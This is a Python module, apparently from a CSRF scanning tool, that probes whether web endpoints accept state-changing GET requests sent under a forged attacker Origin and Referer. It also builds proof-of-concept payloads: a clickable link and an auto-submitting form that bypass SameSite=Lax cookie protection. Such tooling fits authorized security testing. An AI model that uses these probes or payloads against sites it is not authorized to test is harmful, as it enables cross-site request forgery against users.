"""
Auto-extracted from the CrossForge.py monolith (migration pass).
Contains: SameSiteLaxBypassExecutor
"""
from __future__ import annotations

# ═══════════════════════════════════════════════════════════════════════════════
# §1  STDLIB IMPORTS (restored -- see MIGRATION_NOTES.md)
# ═══════════════════════════════════════════════════════════════════════════════
import argparse
import copy
import getpass
import hashlib
import html
import json
import os
import random
import re
import secrets
import socket
import statistics
import sys
import threading
import time
import traceback
import uuid
import warnings
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
try:
    from math import comb
except ImportError:
    def comb(n: int, k: int) -> int:
        if k < 0 or k > n: return 0
        if k == 0 or k == n: return 1
        k = min(k, n - k)
        c = 1
        for i in range(1, k + 1):
            c = c * (n - k + i) // i
        return c
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import (
    parse_qs, quote, urljoin, urlparse, urlunparse, urlencode,
)
import urllib.parse

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print("[FATAL] 'requests' required: pip install requests")
    sys.exit(1)

try:
    from bs4 import BeautifulSoup
    _BS4_OK = True
except ImportError:
    _BS4_OK = False

warnings.filterwarnings("ignore")


# --- cross-module imports (auto-wired) ---
from crossforge.core.utils import sim_delta

class SameSiteLaxBypassExecutor:
    """
    Executes SameSite=Lax specific bypass techniques.

    Why Lax is bypassable:
    - Lax allows cookies on top-level navigation (GET requests via <a> or window.location)
    - If a state-changing action accepts GET, Lax provides ZERO protection
    - form method=GET bypasses Lax restrictions entirely
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def test_lax_nav_bypass(
        self, ep: "Endpoint", baseline: "CSRFBaseline"
    ) -> Dict[str, Any]:
        """
        Test: Does endpoint accept GET with cross-origin Referer?
        Browser sends Lax cookies on top-level GET navigation → bypasses SameSite=Lax.
        """
        hdrs = {
            "Origin":  self._cfg.attacker_origin,
            "Referer": self._cfg.attacker_origin + "/evil.html",
        }
        # Try GET with state-change params from baseline
        params = dict(ep.default_data or {p: "test" for p in ep.params[:4]})
        resp   = self._client.get(ep.url, params=params, pool="replay")
        if not resp:
            return {"bypassed": False, "reason": "no_response"}

        diff = sim_delta(baseline.body, resp.text or "")
        bypassed = (resp.status_code in (200, 201, 302)
                    and diff < baseline.diff_threshold * 2.0)
        return {
            "bypassed":    bypassed,
            "status":      resp.status_code,
            "diff":        round(diff, 4),
            "technique":   "samesite_lax_navigation",
            "poc":         f"<a href='{ep.url}?{urlencode(params)}'>Click me</a>",
            "note":        ("Lax navigation bypass: browser sends cookies on top-level GET nav. "
                            "Victim must click attacker link.") if bypassed else "",
        }

    def test_form_get_bypass(
        self, ep: "Endpoint", baseline: "CSRFBaseline"
    ) -> Dict[str, Any]:
        """
        Test: Send GET request simulating form method=GET submission.
        SameSite=Lax allows cookies on form GET — if server processes it, vulnerable.
        """
        params = dict(ep.default_data or {p: "formtest" for p in ep.params[:4]})
        resp   = self._client.get(ep.url, params=params, pool="replay")
        if not resp:
            return {"bypassed": False, "reason": "no_response"}

        diff     = sim_delta(baseline.body, resp.text or "")
        bypassed = (resp.status_code in (200, 201, 302)
                    and diff < baseline.diff_threshold * 2.0)
        qs       = urlencode(params)
        return {
            "bypassed":  bypassed,
            "status":    resp.status_code,
            "diff":      round(diff, 4),
            "technique": "samesite_form_get",
            "poc":       (f'<form action="{ep.url}" method="GET">'
                          f'{"".join(f"<input name={k} value={v}>" for k,v in params.items())}'
                          f'<script>document.forms[0].submit();</script></form>'),
        }
